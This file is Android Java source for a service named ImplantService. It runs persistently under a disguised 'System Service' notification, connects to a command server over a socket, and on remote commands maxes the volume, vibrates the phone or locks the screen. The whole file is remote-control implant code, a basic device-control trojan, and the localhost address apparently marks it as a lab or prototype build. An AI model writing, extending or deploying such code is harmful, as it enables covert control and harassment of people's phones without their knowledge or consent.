package com.sys.service;

import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.media.AudioManager;
import android.os.IBinder;
import android.os.Vibrator;
import android.app.admin.DevicePolicyManager;
import java.io.*;
import java.net.*;

public class ImplantService extends Service {
    private Socket socket;
    private PrintWriter out;
    private BufferedReader in;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground(1, buildNotification());
        connect();
        return START_STICKY;
    }

    private Notification buildNotification() {
        return new Notification.Builder(this)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .build();
    }

    private void connect() {
        new Thread(() -> {
            try {
                socket = new Socket("127.0.0.1", 8080);
                out = new PrintWriter(socket.getOutputStream(), true);
                in = new BufferedReader(new InputStreamReader(socket.getInputStream()));
                out.println("GET /ws HTTP/1.1\r\nHost: 127.0.0.1\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n");
                String line;
                while ((line = in.readLine()) != null) {
                    if (line.contains("/sound_max")) {
                        AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                        am.setStreamVolume(AudioManager.STREAM_MUSIC,
                            am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
                    } else if (line.contains("/vibrate")) {
                        Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                        if (v != null) v.vibrate(1000);
                    } else if (line.contains("/lock")) {
                        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                        if (dpm != null) dpm.lockNow();
                    }
                }
            } catch (Exception e) {}
        }).start();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
